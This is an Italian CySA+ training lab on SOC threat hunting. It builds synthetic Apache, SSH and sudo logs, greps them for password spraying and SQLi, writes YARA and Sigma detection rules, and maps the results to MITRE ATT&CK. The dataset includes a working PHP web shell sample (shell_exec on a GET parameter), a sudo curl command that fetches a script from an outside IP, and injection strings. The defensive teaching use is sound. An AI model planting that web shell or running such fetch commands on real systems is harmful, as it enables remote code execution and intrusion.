# Lab 01 — Threat Hunting, Correlazione Log, Regex, YARA e Sigma

## Obiettivo
Simulare un ambiente SOC locale in `/tmp/cysa_lab01` con log eterogenei (Apache Web, SSH Auth e Sysmon JSON), applicare tecniche di **Threat Hunting** con `grep`/Regex e `python3`, scrivere e testare una regola **YARA** (o equivalente matcher) e una regola **Sigma**, e mappare gli indicatori rilevati su **MITRE ATT&CK**.

## Domini CS0-003 Coperti
- **Dominio 1 — Security Operations (33%)**: Threat Hunting, IoC vs IoA, MITRE ATT&CK, SIEM correlation.
- **Deep Dive**: Analisi Log, Regex, YARA, Sigma, KQL/SPL.

## Prerequisiti
- Sistema Linux con `bash`, `grep`, `awk`, `python3` (opzionale: `yara` se installato, con fallback Python incluso).

---

## Step 1 — Creazione del Dataset di Telemetria SOC

Crea la directory di lavoro e genera i log realistici di una giornata operativa con eventi legittimi e un'intrusione nascosta:

```bash
mkdir -p /tmp/cysa_lab01/{logs,rules,samples}

cat <<'EOF' > /tmp/cysa_lab01/logs/auth.log
Dec 03 08:12:01 web01 sshd[1011]: Accepted publickey for ops from 10.10.1.5 port 51200 ssh2
Dec 03 08:15:10 web01 sshd[1044]: Failed password for alice from 203.0.113.45 port 44110 ssh2
Dec 03 08:15:12 web01 sshd[1045]: Failed password for bob from 203.0.113.45 port 44112 ssh2
Dec 03 08:15:14 web01 sshd[1046]: Failed password for charlie from 203.0.113.45 port 44115 ssh2
Dec 03 08:15:16 web01 sshd[1047]: Failed password for dave from 203.0.113.45 port 44118 ssh2
Dec 03 08:15:18 web01 sshd[1048]: Failed password for svc_backup from 203.0.113.45 port 44120 ssh2
Dec 03 08:15:20 web01 sshd[1049]: Accepted password for svc_backup from 203.0.113.45 port 44122 ssh2
Dec 03 08:17:02 web01 sudo: svc_backup : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/curl -s http://198.51.100.99/update.sh
EOF

cat <<'EOF' > /tmp/cysa_lab01/logs/web_access.log
10.10.1.20 - - [03/Dec/2026:08:10:00 +0000] "GET /index.html HTTP/1.1" 200 2310 "-" "Mozilla/5.0"
203.0.113.45 - - [03/Dec/2026:08:14:01 +0000] "GET /admin HTTP/1.1" 404 152 "-" "Gobuster/3.6"
203.0.113.45 - - [03/Dec/2026:08:14:02 +0000] "GET /backup.zip HTTP/1.1" 404 152 "-" "Gobuster/3.6"
203.0.113.45 - - [03/Dec/2026:08:14:05 +0000] "GET /login.php?user=admin'+OR+1=1-- HTTP/1.1" 500 512 "-" "sqlmap/1.8"
203.0.113.45 - - [03/Dec/2026:08:18:30 +0000] "GET /uploads/health.php?c=id HTTP/1.1" 200 84 "-" "curl/8.5.0"
EOF

cat <<'EOF' > /tmp/cysa_lab01/samples/health.php
<?php
// Health check placeholder - suspicious artifact
if (isset($_GET['c'])) {
    echo "Result: " . shell_exec($_GET['c']);
}
?>
EOF
```

---

## Step 2 — Threat Hunting con Regex e Frequency Analysis

1. **Rileva il pattern di Password Spraying** nei log SSH (molti utenti unici falliti dallo stesso IP sorgente):

```bash
grep "Failed password" /tmp/cysa_lab01/logs/auth.log \
  | awk '{print $9, $11}' \
  | sort | uniq -c
```

**Output atteso**:
```text
      1 alice 203.0.113.45
      1 bob 203.0.113.45
      1 charlie 203.0.113.45
      1 dave 203.0.113.45
      1 svc_backup 203.0.113.45
```
*Analisi*: 1 tentativo fallito su 5 utenti distinti in 8 secondi da `203.0.113.45`, seguito da `Accepted password for svc_backup`. È un classico **Password Spraying** (MITRE ATT&CK: Credential Access).

2. **Estrai gli indicatori sospetti dai log Web con Regex**:

```bash
grep -Ei "(union|or\+1=1|gobuster|sqlmap|\.php\?c=)" /tmp/cysa_lab01/logs/web_access.log
```

**Output atteso**: Mostra le 4 righe malevole da `203.0.113.45` (directory enumeration, tentativo SQLi con status `500`, accesso riuscito `200` a `/uploads/health.php?c=id`).

---

## Step 3 — Creazione e Test di una Regola YARA

Scrivi una regola YARA per individuare file PHP con pattern di esecuzione comandi:

```bash
cat <<'EOF' > /tmp/cysa_lab01/rules/webshell_php.yar
rule Suspicious_PHP_Command_Exec
{
    meta:
        author = "CySA+ Student"
        description = "Rileva potenziali webshell PHP"
        severity = "high"
    strings:
        $php = "<?php" nocase
        $s1  = "shell_exec(" nocase
        $s2  = "system(" nocase
        $s3  = "passthru(" nocase
    condition:
        $php and any of ($s*)
}
EOF
```

Esegui la scansione (usa `yara` se disponibile, oppure lo script di verifica Python):

```bash
if command -v yara >/dev/null 2>&1; then
    yara -r /tmp/cysa_lab01/rules/webshell_php.yar /tmp/cysa_lab01/samples/
else
    python3 -c '
import pathlib, re
for p in pathlib.Path("/tmp/cysa_lab01/samples").rglob("*"):
    if p.is_file():
        txt = p.read_text(errors="ignore")
        if re.search(r"<\?php", txt, re.I) and re.search(r"(shell_exec|system|passthru)\s*\(", txt, re.I):
            print(f"MATCH [Suspicious_PHP_Command_Exec] -> {p}")
'
fi
```

**Output atteso**:
`Suspicious_PHP_Command_Exec /tmp/cysa_lab01/samples/health.php` (o `MATCH [Suspicious_PHP_Command_Exec] -> /tmp/cysa_lab01/samples/health.php`).

---

## Step 4 — Scrittura della Regola Sigma di Detection

Converti la scoperta del threat hunting in una regola **Sigma** riutilizzabile:

```bash
cat <<'EOF' > /tmp/cysa_lab01/rules/linux_sudo_curl_download.yml
title: Suspicious Sudo Curl Remote Script Execution
id: 7a11c3d2-4f9b-41a0-8e22-1c9d0e3f5b10
status: experimental
description: Rileva l'uso di sudo con curl verso indirizzi IP esterni per scaricare payload.
logsource:
    product: linux
    service: auth
detection:
    selection:
        - 'sudo:'
        - 'COMMAND=/usr/bin/curl'
    condition: all of selection
level: high
tags:
    - attack.execution
    - attack.command_and_control
EOF
```

---

## Verifica Finale
Controlla di aver completato tutti gli artefatti e di saper rispondere alle domande di controllo:

```bash
ls -la /tmp/cysa_lab01/logs /tmp/cysa_lab01/rules /tmp/cysa_lab01/samples
```

1. **Qual è la differenza tra l'attacco su `auth.log` e un brute force classico?**
   *Risposta*: È **Password Spraying** (pochi tentativi per utente su molti account) per eludere le soglie di Account Lockout.
2. **Quale tattica MITRE ATT&CK rappresenta `health.php`?**
   *Risposta*: **Persistence** (Server Software Component — Web Shell).
3. **Pulizia opzionale**: `rm -rf /tmp/cysa_lab01`
